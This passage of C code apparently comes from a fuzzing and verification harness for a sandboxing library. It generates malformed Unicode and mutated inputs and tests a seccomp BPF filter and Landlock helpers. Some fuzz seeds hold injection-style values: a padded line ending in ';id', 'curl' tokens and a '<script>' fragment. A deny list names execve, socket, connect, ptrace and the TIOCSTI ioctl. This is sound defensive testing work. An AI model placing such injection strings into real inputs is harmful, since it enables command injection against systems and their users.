            break;
        }
        case 3: { /* Zalgo combining-mark bursts */
            uint32_t base_chars = 1U + prng_u32(rng, 16U);
            for (uint32_t b = 0U; b < base_chars && pos + 4U < cap; ++b) {
                uint8_t ch = (uint8_t)('a' + prng_u32(rng, 26U));
                pos = append_bytes(buf, pos, cap, &ch, 1U);
                uint32_t marks = 1U + prng_u32(rng, 40U);
                for (uint32_t m = 0U; m < marks && pos + 4U < cap; ++m) {
                    uint32_t range = prng_u32(rng, 5U);
                    uint32_t cp = 0x0300U + prng_u32(rng, 0x70U);
                    if (range == 1U) cp = 0x1AB0U + prng_u32(rng, 0x50U);
                    else if (range == 2U) cp = 0x1DC0U + prng_u32(rng, 0x40U);
                    else if (range == 3U) cp = 0x20D0U + prng_u32(rng, 0x30U);
                    else if (range == 4U) cp = 0x064BU + prng_u32(rng, 0x15U);
                    pos = append_utf8_cp(buf, pos, cap, cp);
                }
            }
            break;
        }
        case 4: { /* Malformed UTF-8: overlong, surrogate, >U+10FFFF, truncated 2/3/4-byte */
            uint32_t pieces = 1U + prng_u32(rng, 64U);
            for (uint32_t i = 0U; i < pieces && pos + 4U < cap; ++i) {
                uint32_t t = prng_u32(rng, 10U);
                if (t == 0U) { /* Overlong 2-byte */
                    uint8_t seq[2] = { (uint8_t)(0xC0U + prng_u32(rng, 2U)), (uint8_t)(0x80U + prng_u32(rng, 0x40U)) };
                    pos = append_bytes(buf, pos, cap, seq, 2U);
                } else if (t == 1U) { /* Overlong 3-byte */
                    uint8_t seq[3] = { 0xE0U, (uint8_t)(0x80U + prng_u32(rng, 0x20U)), (uint8_t)(0x80U + prng_u32(rng, 0x40U)) };
                    pos = append_bytes(buf, pos, cap, seq, 3U);
                } else if (t == 2U) { /* UTF-16 surrogate */
                    uint8_t seq[3] = { 0xEDU, (uint8_t)(0xA0U + prng_u32(rng, 0x20U)), (uint8_t)(0x80U + prng_u32(rng, 0x40U)) };
                    pos = append_bytes(buf, pos, cap, seq, 3U);
                } else if (t == 3U) { /* Overlong 4-byte */
                    uint8_t seq[4] = { 0xF0U, (uint8_t)(0x80U + prng_u32(rng, 0x10U)), 0x80U, 0x80U };
                    pos = append_bytes(buf, pos, cap, seq, 4U);
                } else if (t == 4U) { /* > U+10FFFF */
                    uint8_t seq[4] = { 0xF4U, (uint8_t)(0x90U + prng_u32(rng, 0x30U)), 0x80U, 0x80U };
                    pos = append_bytes(buf, pos, cap, seq, 4U);
                } else if (t == 5U) { /* Truncated 4-byte (1..3 bytes) */
                    uint8_t seq[3] = { (uint8_t)(0xF0U + prng_u32(rng, 5U)), 0x9FU, 0x98U };
                    pos = append_bytes(buf, pos, cap, seq, 1U + prng_u32(rng, 3U));
                } else if (t == 6U) { /* Valid 4-byte emoji / SMP */
                    uint32_t cp = 0x10000U + prng_u32(rng, 0xFFFFFU);
                    pos = append_utf8_cp(buf, pos, cap, cp);
                } else if (t == 7U) { /* Valid 2-byte & 3-byte UTF-8 (Latin-1, CJK, Kana) */
                    uint32_t cp = (prng_u32(rng, 2U) == 0U)
                                      ? (0x00C0U + prng_u32(rng, 0x40U))
                                      : (0x4E00U + prng_u32(rng, 0x5000U));
                    pos = append_utf8_cp(buf, pos, cap, cp);
                } else if (t == 8U) { /* Raw 0x80..0x9F C1 & invalid 0xF5..0xFF */
                    uint8_t b = (prng_u32(rng, 2U) == 0U)
                                    ? (uint8_t)(0x80U + prng_u32(rng, 0x20U))
                                    : (uint8_t)(0xF5U + prng_u32(rng, 11U));
                    pos = append_bytes(buf, pos, cap, &b, 1U);
                } else { /* NUL / ESC / CR / XML */
                    static const uint8_t HOT[] = { 0x00, 0x1B, 0x0D, 0x0A, 0x09, 0x7F, '<', '>', '&', '"', '\'' };
                    uint8_t b = HOT[prng_u32(rng, (uint32_t)sizeof(HOT))];
                    pos = append_bytes(buf, pos, cap, &b, 1U);
                }
            }
            break;
        }
        case 5: { /* Pure ASCII SWAR + CR overwrite + horizontal padding + quotes/comments */
            uint32_t len = 1U + prng_u32(rng, 512U);
            if (len > cap) len = (uint32_t)cap;
            for (uint32_t i = 0U; i < len; ++i) {
                uint32_t r = prng_u32(rng, 20U);
                if (r == 0U) buf[pos++] = '\r';
                else if (r == 1U) buf[pos++] = '\n';
                else if (r == 2U) buf[pos++] = '\t';
                else if (r == 3U) buf[pos++] = '\0';
                else if (r == 4U) buf[pos++] = 0x1BU;
                else if (r == 5U) buf[pos++] = (uint8_t)"<>\"'&#\\"[prng_u32(rng, 7U)];
                else if (r < 12U) buf[pos++] = ' ';
                else buf[pos++] = (uint8_t)(0x21U + prng_u32(rng, 94U));
            }
            break;
        }
        case 6: { /* Pango XML + multi-byte UTF-8 boundary interleaving */
            uint32_t items = 1U + prng_u32(rng, 40U);
            for (uint32_t i = 0U; i < items && pos + 8U < cap; ++i) {
                uint32_t r = prng_u32(rng, 6U);
                if (r == 0U) pos = append_bytes(buf, pos, cap, "<script>&\"'", 1U + prng_u32(rng, 11U));
                else if (r == 1U) pos = append_utf8_cp(buf, pos, cap, 0x00C0U + prng_u32(rng, 64U));
                else if (r == 2U) pos = append_utf8_cp(buf, pos, cap, 0x5000U + prng_u32(rng, 0x4FFFU));
                else if (r == 3U) pos = append_utf8_cp(buf, pos, cap, 0x1F600U + prng_u32(rng, 80U));
                else if (r == 4U) pos = append_bytes(buf, pos, cap, "\x1b[31m<x>\x1b[0m", 12U);
                else pos = append_utf8_cp(buf, pos, cap, 0x202EU);
            }
            break;
        }
        case 7: { /* Mixed-script homoglyph + quote + comment + backslash state machine */
            uint32_t toks = 1U + prng_u32(rng, 40U);
            static const uint32_t HOMOS[] = {
                0x0430U, 0x0435U, 0x043EU, 0x0440U, 0x0441U, 0x0443U, 0x0445U,
                0x03B1U, 0x03BFU, 0x03C1U, 0x0561U, 0x13A0U, 0x0131U,
                0xFF21U, 0x1D400U, 0x2160U, 0x2013U, 0x2212U, 0x00A0U, 0x3000U
            };
            for (uint32_t t = 0U; t < toks && pos + 8U < cap; ++t) {
                uint32_t m = prng_u32(rng, 6U);
                if (m == 0U) pos = append_bytes(buf, pos, cap, "curl", 4U);
                else if (m == 1U) pos = append_utf8_cp(buf, pos, cap, HOMOS[prng_u32(rng, (uint32_t)(sizeof(HOMOS) / sizeof(HOMOS[0])))]);
                else if (m == 2U) pos = append_bytes(buf, pos, cap, "'\"\\# ", 1U + prng_u32(rng, 5U));
                else if (m == 3U) pos = append_bytes(buf, pos, cap, "   ", 3U);
                else if (m == 4U) pos = append_utf8_cp(buf, pos, cap, 0x00A0U);
                else pos = append_bytes(buf, pos, cap, "\n", 1U);
            }
            break;
        }
        case 8: { /* Pure random bytes (0..255) of lengths 0..512 */
            size_t len = prng_u32(rng, 513U);
            if (len > cap) len = cap;
            for (size_t i = 0U; i < len; ++i) {
                buf[i] = (uint8_t)prng_u32(rng, 256U);
            }
            pos = len;
            break;
        }
        case 9: { /* Long line > 1024 bytes + horizontal padding + Unicode spaces */
            size_t target = 1020U + prng_u32(rng, 1200U);
            if (target > cap) target = cap;
            uint32_t sub = prng_u32(rng, 3U);
            if (sub == 0U) {
                memset(buf, 'A', target);
                pos = target;
            } else if (sub == 1U) {
                memset(buf, ' ', target);
                if (target > 4U) memcpy(buf + target - 4U, ";id\n", 4U);
                pos = target;
            } else {
                while (pos + 3U <= target) {
                    pos = append_utf8_cp(buf, pos, cap, 0x3000U);
                }
            }
            break;
        }
        case 10: { /* Heavy NUL & C0/C1/DEL storm */
            size_t len = 1U + prng_u32(rng, 256U);
            if (len > cap) len = cap;
            for (size_t i = 0U; i < len; ++i) {
                uint32_t r = prng_u32(rng, 4U);
                if (r == 0U) buf[i] = (uint8_t)prng_u32(rng, 0x20U);
                else if (r == 1U) buf[i] = (uint8_t)(0x7FU + prng_u32(rng, 0x21U));
                else if (r == 2U) buf[i] = 0x00U;
                else buf[i] = 0x1BU;
            }
            pos = len;
            break;
        }
        case 11: { /* Tiny 1..16 byte focused edge inputs */
            size_t len = prng_u32(rng, 17U);
            if (len > cap) len = cap;
            for (size_t i = 0U; i < len; ++i) {
                uint32_t r = prng_u32(rng, 5U);
                if (r == 0U) buf[i] = (uint8_t)prng_u32(rng, 256U);
                else if (r == 1U) buf[i] = (uint8_t)"<>\"'&\x1b\r\n\0"[prng_u32(rng, 9U)];
                else if (r == 2U) buf[i] = (uint8_t)(0xC0U + prng_u32(rng, 0x40U));
                else if (r == 3U) buf[i] = (uint8_t)(0x80U + prng_u32(rng, 0x40U));
                else buf[i] = (uint8_t)(0x20U + prng_u32(rng, 95U));
            }
            pos = len;
            break;
        }
        case 12: { /* Pure CJK + Latin-1 accented + BiDi fast-path mix */
            uint32_t n = 1U + prng_u32(rng, 80U);
            for (uint32_t i = 0U; i < n && pos + 4U < cap; ++i) {
                uint32_t r = prng_u32(rng, 5U);
                if (r == 0U) pos = append_utf8_cp(buf, pos, cap, 0x5000U + prng_u32(rng, 0x4FFFU));
                else if (r == 1U) pos = append_utf8_cp(buf, pos, cap, 0x00C0U + prng_u32(rng, 0x40U));
                else if (r == 2U) pos = append_utf8_cp(buf, pos, cap, 0x202AU + prng_u32(rng, 5U));
                else if (r == 3U) pos = append_utf8_cp(buf, pos, cap, 0x200BU + prng_u32(rng, 3U));
                else pos = append_bytes(buf, pos, cap, "abc", 3U);
            }
            break;
        }
        default: { /* Spliced multi-seed combo */
            uint32_t k = 2U + prng_u32(rng, 4U);
            for (uint32_t i = 0U; i < k && pos < cap; ++i) {
                const seed_entry_t *se = &SEEDS[prng_u32(rng, (uint32_t)NUM_SEEDS)];
                pos = append_bytes(buf, pos, cap, se->data, se->len);
            }
            break;
        }
    }
    return pos;
}

/* Classic AFL-style deterministic/PRNG mutation engine */
static size_t mutate_buffer(prng_state_t *rng, uint8_t *buf, size_t len, size_t cap) {
    uint32_t ops = 1U + prng_u32(rng, 6U);
    for (uint32_t op_i = 0U; op_i < ops; ++op_i) {
        uint32_t op = prng_u32(rng, 8U);
        if (op == 0U && len > 0U) { /* Single bit flip */
            size_t idx = prng_u32(rng, (uint32_t)len);
            buf[idx] ^= (uint8_t)(1U << prng_u32(rng, 8U));
        } else if (op == 1U && len > 0U) { /* Byte flip / replace with interesting byte */
            static const uint8_t INTERESTING[] = {
                0x00, 0x07, 0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x1B,
                0x20, 0x22, 0x26, 0x27, 0x3C, 0x3E, 0x5B, 0x5C,
                0x5D, 0x7E, 0x7F, 0x80, 0x85, 0x90, 0x98, 0x9B,
                0x9C, 0x9D, 0x9E, 0x9F, 0xC0, 0xC2, 0xC3, 0xE0,
                0xE2, 0xE5, 0xED, 0xF0, 0xF3, 0xF4, 0xF5, 0xFF
            };
            size_t idx = prng_u32(rng, (uint32_t)len);
            buf[idx] = INTERESTING[prng_u32(rng, (uint32_t)sizeof(INTERESTING))];
        } else if (op == 2U && len > 0U) { /* Arithmetic +/- 1..35 */
            size_t idx = prng_u32(rng, (uint32_t)len);
            int delta = (int)prng_u32(rng, 35U) + 1;
            if (prng_u32(rng, 2U) == 0U) buf[idx] = (uint8_t)(buf[idx] + (uint8_t)delta);
            else buf[idx] = (uint8_t)(buf[idx] - (uint8_t)delta);
        } else if (op == 3U && len > 1U) { /* Delete chunk */
            size_t del_len = 1U + prng_u32(rng, (uint32_t)(len < 32U ? len : 32U));
            if (del_len >= len) {
                len = 0U;
            } else {
                size_t at = prng_u32(rng, (uint32_t)(len - del_len));
                memmove(buf + at, buf + at + del_len, len - at - del_len);
                len -= del_len;
            }
        } else if (op == 4U && len < cap) { /* Insert random / token bytes */
            const seed_entry_t *se = &SEEDS[prng_u32(rng, (uint32_t)NUM_SEEDS)];
            size_t ins_len = se->len;
            if (ins_len > cap - len) ins_len = cap - len;
            if (ins_len > 0U) {
                size_t at = (len > 0U) ? prng_u32(rng, (uint32_t)(len + 1U)) : 0U;
                if (at < len) memmove(buf + at + ins_len, buf + at, len - at);
                memcpy(buf + at, se->data, ins_len);
                len += ins_len;
            }
        } else if (op == 5U && len > 0U && len < cap) { /* Duplicate slice */
            size_t src = prng_u32(rng, (uint32_t)len);
            size_t max_c = len - src;
            if (max_c > 64U) max_c = 64U;
            size_t cnt = 1U + prng_u32(rng, (uint32_t)max_c);
            if (cnt > cap - len) cnt = cap - len;
            if (cnt > 0U) {
                size_t dst = prng_u32(rng, (uint32_t)(len + 1U));
                uint8_t tmp[64];
                memcpy(tmp, buf + src, cnt);
                if (dst < len) memmove(buf + dst + cnt, buf + dst, len - dst);
                memcpy(buf + dst, tmp, cnt);
                len += cnt;
            }
        } else if (op == 6U) { /* Splice with another seed */
            const seed_entry_t *se = &SEEDS[prng_u32(rng, (uint32_t)NUM_SEEDS)];
            size_t cut_a = (len > 0U) ? prng_u32(rng, (uint32_t)(len + 1U)) : 0U;
            size_t cut_b = (se->len > 0U) ? prng_u32(rng, (uint32_t)se->len) : 0U;
            size_t tail_b = se->len - cut_b;
            if (cut_a + tail_b > cap) tail_b = cap - cut_a;
            if (tail_b > 0U) memcpy(buf + cut_a, se->data + cut_b, tail_b);
            len = cut_a + tail_b;
        } else if (op == 7U && len > 0U) { /* Truncate tail */
            len = prng_u32(rng, (uint32_t)len);
        }
    }
    return len;
}

/* ============================================================================
 * Confinement Helpers Verification + BPF Static Verifier & Simulator
 * ============================================================================ */

static bool bpf_static_verify(const struct sock_filter *prog, size_t n) {
    if (prog == NULL || n == 0U) return false;
    for (size_t i = 0U; i < n; ++i) {
        uint16_t cls = BPF_CLASS(prog[i].code);
        if (cls == BPF_JMP) {
            if (BPF_OP(prog[i].code) == BPF_JA) {
                if (i + 1U + (size_t)prog[i].k >= n) return false;
            } else {
                if (i + 1U + (size_t)prog[i].jt >= n) return false;
                if (i + 1U + (size_t)prog[i].jf >= n) return false;
            }
        } else if (cls == BPF_LD) {
            if (BPF_MODE(prog[i].code) == BPF_ABS) {
                if ((prog[i].k & 3U) != 0U) return false;
                if ((size_t)prog[i].k + 4U > sizeof(struct seccomp_data)) return false;
            }
        }
    }
    if (BPF_CLASS(prog[n - 1U].code) != BPF_RET) {
        return false;
    }
    return true;
}

static uint32_t bpf_eval_seccomp(const struct sock_filter *prog, size_t n, const struct seccomp_data *sd) {
    uint32_t acc = 0U;
    size_t pc = 0U;
    const uint8_t *raw = (const uint8_t *)sd;
    size_t steps = 0U;
    while (pc < n && steps < n + 16U) {
        steps++;
        const struct sock_filter *ins = &prog[pc];
        uint16_t cls = BPF_CLASS(ins->code);
        if (cls == BPF_LD && BPF_SIZE(ins->code) == BPF_W && BPF_MODE(ins->code) == BPF_ABS) {
            uint32_t v = 0U;
            memcpy(&v, raw + ins->k, 4U);
            acc = v;
            pc++;
        } else if (cls == BPF_JMP) {
            uint16_t op = BPF_OP(ins->code);
            bool cond = false;
            if (op == BPF_JA) {
                pc += 1U + (size_t)ins->k;
                continue;
            } else if (op == BPF_JEQ) {
                cond = (acc == ins->k);
            } else if (op == BPF_JGT) {
                cond = (acc > ins->k);
            } else if (op == BPF_JGE) {
                cond = (acc >= ins->k);
            } else if (op == BPF_JSET) {
                cond = ((acc & ins->k) != 0U);
            } else {
                return UINT32_MAX;
            }
            pc += 1U + (size_t)(cond ? ins->jt : ins->jf);
        } else if (cls == BPF_RET) {
            return ins->k;
        } else {
            return UINT32_MAX;
        }
    }
    return UINT32_MAX;
}

static void verify_confinement_helpers(fuzz_stats_t *st, prng_state_t *rng) {
    /* 1. hs_explicit_bzero across 0..65536 bytes + unaligned offsets + tight ASan mallocs */
    hs_explicit_bzero(NULL, 0U);
    hs_explicit_bzero(NULL, 128U);
    st->confinement_bzero_checks += 2U;

    static const size_t BZERO_SIZES[] = {
        0U, 1U, 2U, 3U, 4U, 5U, 7U, 8U, 9U, 15U, 16U, 17U, 31U, 32U, 33U,
        63U, 64U, 65U, 127U, 128U, 255U, 256U, 511U, 512U, 1023U, 1024U,
        4095U, 4096U, 4097U, 16384U, 32768U, 65535U, 65536U
    };
    static const size_t UNALIGNED_OFFS[] = { 0U, 1U, 2U, 3U, 5U, 7U, 13U, 15U };

    for (size_t si = 0U; si < sizeof(BZERO_SIZES) / sizeof(BZERO_SIZES[0]); ++si) {
        size_t sz = BZERO_SIZES[si];
        for (size_t oi = 0U; oi < sizeof(UNALIGNED_OFFS) / sizeof(UNALIGNED_OFFS[0]); ++oi) {
            size_t off = UNALIGNED_OFFS[oi];
            size_t total = off + sz + 16U;
            uint8_t *mem = (uint8_t *)malloc(total);
            if (mem == NULL) {
                st->confinement_failures++;
                continue;
            }
            memset(mem, 0x5AU, total);
            hs_explicit_bzero(mem + off, sz);

            bool ok = true;
            for (size_t k = 0U; k < off; ++k) {
                if (mem[k] != 0x5AU) ok = false;
            }
            for (size_t k = 0U; k < sz; ++k) {
                if (mem[off + k] != 0x00U) ok = false;
            }
            for (size_t k = 0U; k < 16U; ++k) {
                if (mem[off + sz + k] != 0x5AU) ok = false;
            }
            free(mem);
            st->confinement_bzero_checks++;
            if (!ok) {
                st->confinement_failures++;
                record_failure(st, 0U, "confinement_bzero", "hs_explicit_bzero failed zero/guard check",
                               NULL, sz, NULL, 0U, off, 0);
            }
        }
    }

    /* Random sizes in [0..65536] with exact-size malloc for tight ASan redzones */
    for (uint32_t i = 0U; i < 256U; ++i) {
        size_t sz = (size_t)prng_u32(rng, 65537U);
        uint8_t *mem = (uint8_t *)malloc(sz > 0U ? sz : 1U);
        if (mem != NULL) {
            if (sz > 0U) memset(mem, 0xCDU, sz);
            hs_explicit_bzero(mem, sz);
            bool ok = true;
            for (size_t k = 0U; k < sz; ++k) {
                if (mem[k] != 0x00U) { ok = false; break; }
            }
            free(mem);
            st->confinement_bzero_checks++;
            if (!ok) {
                st->confinement_failures++;
                record_failure(st, i, "confinement_bzero", "hs_explicit_bzero random size failed",
                               NULL, sz, NULL, 0U, 0U, 0);
            }
        }
    }

    /* 2. hs_landlock_fill_ruleset_attr() ABI negotiation & wire-size checks */
    struct hs_landlock_ruleset_attr attr;
    if (hs_landlock_fill_ruleset_attr(1, NULL) != 0U ||
        hs_landlock_fill_ruleset_attr(0, &attr) != 0U ||
        hs_landlock_fill_ruleset_attr(-1, &attr) != 0U ||
        hs_landlock_fill_ruleset_attr(INT_MIN, &attr) != 0U) {
        st->confinement_failures++;
        record_failure(st, 0U, "confinement_landlock", "invalid ABI did not return 0",
                       NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->confinement_landlock_checks += 4U;

    uint64_t prev_fs = 0U, prev_net = 0U, prev_scoped = 0U;
    size_t prev_sz = 0U;
    for (int abi = 1; abi <= 20; ++abi) {
        size_t sz = hs_landlock_fill_ruleset_attr(abi, &attr);
        st->confinement_landlock_checks++;
        size_t expected_sz = (abi < 4) ? 8U : (abi < 6) ? 16U : (abi < 10) ? 24U : 48U;
        if (sz != expected_sz ||
            (attr.handled_access_fs & prev_fs) != prev_fs ||
            (attr.handled_access_net & prev_net) != prev_net ||
            (attr.scoped & prev_scoped) != prev_scoped ||
            sz < prev_sz) {
            st->confinement_failures++;
            record_failure(st, (uint64_t)abi, "confinement_landlock", "wire size or monotonic mask violation",
                           NULL, sz, NULL, 0U, expected_sz, 0);
        }
        prev_fs = attr.handled_access_fs;
        prev_net = attr.handled_access_net;
        prev_scoped = attr.scoped;
        prev_sz = sz;
    }
    /* High extreme ABI (INT_MAX) clamps cleanly to ABI 10 */
    size_t sz_max = hs_landlock_fill_ruleset_attr(INT_MAX, &attr);
    st->confinement_landlock_checks++;
    if (sz_max != 48U || attr.handled_access_fs != prev_fs) {
        st->confinement_failures++;
        record_failure(st, 0U, "confinement_landlock", "INT_MAX ABI clamp mismatch",
                       NULL, sz_max, NULL, 0U, 48U, 0);
    }

    /* Live kernel Landlock ABI probe (read-only query, does not confine process) */
    st->live_landlock_abi = hs_landlock_get_abi();
    st->confinement_landlock_checks++;

    /* 3. hs_build_seccomp_bpf() across 0..512 capacities with tight mallocs */
    if (hs_build_seccomp_bpf(NULL, 512U) != 0U) {
        st->confinement_failures++;
        record_failure(st, 0U, "confinement_bpf", "NULL out_prog did not return 0",
                       NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->confinement_bpf_cap_checks++;

    struct sock_filter full_prog[512];
    size_t full_cnt = hs_build_seccomp_bpf(full_prog, 512U);
    st->bpf_insn_count = full_cnt;
    if (full_cnt == 0U || full_cnt > 512U || !bpf_static_verify(full_prog, full_cnt)) {
        st->confinement_failures++;
        record_failure(st, 0U, "confinement_bpf", "full BPF program failed static verification",
                       NULL, full_cnt, NULL, 0U, 512U, 0);
        return;
    }

    for (size_t cap = 0U; cap <= full_cnt + 8U; ++cap) {
        struct sock_filter *tight = (struct sock_filter *)malloc(
            (cap > 0U ? cap : 1U) * sizeof(struct sock_filter)
        );
        if (tight == NULL) {
            st->confinement_failures++;
            continue;
        }
        size_t got = hs_build_seccomp_bpf(tight, cap);
        st->confinement_bpf_cap_checks++;
        if (cap < full_cnt) {
            if (got != 0U) {
                st->confinement_failures++;
                record_failure(st, cap, "confinement_bpf", "under-sized cap did not fail closed with 0",
                               NULL, got, NULL, 0U, cap, 0);
            }
        } else {
            if (got != full_cnt || memcmp(tight, full_prog, full_cnt * sizeof(struct sock_filter)) != 0) {
                st->confinement_failures++;
                record_failure(st, cap, "confinement_bpf", "deterministic BPF output mismatch",
                               NULL, got, NULL, 0U, cap, 0);
            }
        }
        free(tight);
    }

    /* 4. Deterministic BPF VM simulation over targeted + randomized seccomp_data */
    const uint32_t ret_eperm = (uint32_t)(SECCOMP_RET_ERRNO | (EPERM & SECCOMP_RET_DATA));
    struct seccomp_data sd;

    /* Wrong architecture -> KILL_PROCESS */
    memset(&sd, 0, sizeof(sd));
    sd.arch = AUDIT_ARCH_I386;
    sd.nr = HS_NR_read;
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != SECCOMP_RET_KILL_PROCESS) {
        st->confinement_failures++;
        record_failure(st, 1U, "confinement_bpf_vm", "wrong arch not killed", NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->confinement_bpf_vm_checks++;

    /* x32 ABI -> EPERM */
    memset(&sd, 0, sizeof(sd));
    sd.arch = AUDIT_ARCH_X86_64;
    sd.nr = (int)(HS_NR_write | HS_X32_SYSCALL_BIT);
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
        st->confinement_failures++;
        record_failure(st, 2U, "confinement_bpf_vm", "x32 ABI not rejected", NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->confinement_bpf_vm_checks++;

    /* ioctl TIOCSTI/TIOCLINUX/TIOCSCTTY/TIOCSETD -> EPERM; benign -> ALLOW */
    const uint32_t bad_ioctls[4] = { HS_TIOCSTI, HS_TIOCLINUX, HS_TIOCSCTTY, HS_TIOCSETD };
    for (size_t i = 0U; i < 4U; ++i) {
        memset(&sd, 0, sizeof(sd));
        sd.arch = AUDIT_ARCH_X86_64;
        sd.nr = HS_NR_ioctl;
        sd.args[1] = bad_ioctls[i];
        if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
            st->confinement_failures++;
            record_failure(st, i, "confinement_bpf_vm", "dangerous ioctl not denied", NULL, 0U, NULL, 0U, 0U, 0);
        }
        st->confinement_bpf_vm_checks++;
    }
    memset(&sd, 0, sizeof(sd));
    sd.arch = AUDIT_ARCH_X86_64;
    sd.nr = HS_NR_ioctl;
    sd.args[1] = 0x541BU; /* FIONREAD */
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != SECCOMP_RET_ALLOW) {
        st->confinement_failures++;
        record_failure(st, 0U, "confinement_bpf_vm", "benign ioctl denied", NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->confinement_bpf_vm_checks++;

    /* prctl: PR_SET_DUMPABLE=0 -> ALLOW; PR_SET_DUMPABLE=1 or high-bit -> EPERM */
    memset(&sd, 0, sizeof(sd));
    sd.arch = AUDIT_ARCH_X86_64;
    sd.nr = HS_NR_prctl;
    sd.args[0] = (uint64_t)PR_SET_DUMPABLE;
    sd.args[1] = 0ULL;
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != SECCOMP_RET_ALLOW) {
        st->confinement_failures++;
        record_failure(st, 0U, "confinement_bpf_vm", "PR_SET_DUMPABLE=0 denied", NULL, 0U, NULL, 0U, 0U, 0);
    }
    sd.args[1] = 1ULL;
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
        st->confinement_failures++;
        record_failure(st, 1U, "confinement_bpf_vm", "PR_SET_DUMPABLE=1 allowed", NULL, 0U, NULL, 0U, 0U, 0);
    }
    sd.args[1] = (1ULL << 32);
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
        st->confinement_failures++;
        record_failure(st, 2U, "confinement_bpf_vm", "PR_SET_DUMPABLE high-32bit allowed", NULL, 0U, NULL, 0U, 0U, 0);
    }
    sd.args[0] = (uint64_t)PR_SET_DUMPABLE | (1ULL << 32);
    sd.args[1] = 0ULL;
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
        st->confinement_failures++;
        record_failure(st, 3U, "confinement_bpf_vm", "prctl arg0 high-32bit allowed", NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->confinement_bpf_vm_checks += 4U;

    /* W^X on mmap/mprotect/pkey_mprotect */
    const int wx_nrs[2] = { HS_NR_mmap, HS_NR_mprotect };
    for (size_t i = 0U; i < 2U; ++i) {
        memset(&sd, 0, sizeof(sd));
        sd.arch = AUDIT_ARCH_X86_64;
        sd.nr = wx_nrs[i];
        sd.args[2] = (uint64_t)(PROT_READ | PROT_EXEC);
        if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
            st->confinement_failures++;
            record_failure(st, i, "confinement_bpf_vm", "PROT_EXEC allowed on mmap/mprotect", NULL, 0U, NULL, 0U, 0U, 0);
        }
        sd.args[2] = (uint64_t)(PROT_READ | PROT_WRITE);
        if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != SECCOMP_RET_ALLOW) {
            st->confinement_failures++;
            record_failure(st, i, "confinement_bpf_vm", "PROT_READ|PROT_WRITE denied on mmap/mprotect", NULL, 0U, NULL, 0U, 0U, 0);
        }
        st->confinement_bpf_vm_checks += 2U;
    }
    memset(&sd, 0, sizeof(sd));
    sd.arch = AUDIT_ARCH_X86_64;
    sd.nr = HS_NR_pkey_mprotect;
    sd.args[2] = (uint64_t)PROT_READ;
    if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
        st->confinement_failures++;
        record_failure(st, 0U, "confinement_bpf_vm", "pkey_mprotect not denied unconditionally", NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->confinement_bpf_vm_checks++;

    /* Critical denied syscalls & allowed compute syscalls */
    const int must_deny[] = {
        HS_NR_execve, HS_NR_execveat, HS_NR_fork, HS_NR_clone, HS_NR_clone3,
        HS_NR_socket, HS_NR_connect, HS_NR_bind, HS_NR_socketpair,
        HS_NR_open, HS_NR_openat, HS_NR_openat2, HS_NR_unlinkat,
        HS_NR_ptrace, HS_NR_pidfd_open, HS_NR_memfd_create, HS_NR_memfd_secret,
        HS_NR_io_uring_setup, HS_NR_bpf, HS_NR_unshare, HS_NR_mount,
        HS_NR_shmget, HS_NR_add_key, HS_NR_personality, HS_NR_userfaultfd
    };
    for (size_t i = 0U; i < sizeof(must_deny) / sizeof(must_deny[0]); ++i) {
        memset(&sd, 0, sizeof(sd));
        sd.arch = AUDIT_ARCH_X86_64;
        sd.nr = must_deny[i];
        if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != ret_eperm) {
            st->confinement_failures++;
            record_failure(st, (uint64_t)must_deny[i], "confinement_bpf_vm", "denied syscall allowed", NULL, 0U, NULL, 0U, 0U, 0);
        }
        st->confinement_bpf_vm_checks++;
    }
    const int must_allow[] = { HS_NR_read, HS_NR_write, HS_NR_close };
    for (size_t i = 0U; i < sizeof(must_allow) / sizeof(must_allow[0]); ++i) {
        memset(&sd, 0, sizeof(sd));
        sd.arch = AUDIT_ARCH_X86_64;
        sd.nr = must_allow[i];
        if (bpf_eval_seccomp(full_prog, full_cnt, &sd) != SECCOMP_RET_ALLOW) {
            st->confinement_failures++;
            record_failure(st, (uint64_t)must_allow[i], "confinement_bpf_vm", "allowed syscall denied", NULL, 0U, NULL, 0U, 0U, 0);
        }
        st->confinement_bpf_vm_checks++;
    }

    /* Fuzz 10,000 random seccomp_data packets through BPF VM verifying valid verdict & termination */
    for (uint32_t i = 0U; i < 10000U; ++i) {
        memset(&sd, 0, sizeof(sd));
        sd.arch = (prng_u32(rng, 16U) == 0U) ? prng_u32(rng, 0xFFFFFFFFU) : AUDIT_ARCH_X86_64;
        sd.nr = (int)prng_u32(rng, 600U);
        if (prng_u32(rng, 16U) == 0U) sd.nr |= (int)HS_X32_SYSCALL_BIT;
        for (size_t a = 0U; a < 6U; ++a) sd.args[a] = prng_next(rng);
        uint32_t v = bpf_eval_seccomp(full_prog, full_cnt, &sd);
        st->confinement_bpf_vm_checks++;
        if (v != SECCOMP_RET_ALLOW && v != ret_eperm && v != SECCOMP_RET_KILL_PROCESS) {
            st->confinement_failures++;
            record_failure(st, i, "confinement_bpf_vm", "unexpected BPF return action", NULL, 0U, NULL, 0U, 0U, 0);
        }
    }

    /* 5. hs_run_confinement_probe invalid IDs */
    const int invalid_ids[] = { INT_MIN, -100, -1, 0, 37, 999, INT_MAX };
    for (size_t i = 0U; i < sizeof(invalid_ids) / sizeof(invalid_ids[0]); ++i) {
        int out_e = 0;
        int r1 = hs_run_confinement_probe(invalid_ids[i], &out_e);
        int r2 = hs_run_confinement_probe(invalid_ids[i], NULL);
        st->confinement_probe_checks += 2U;
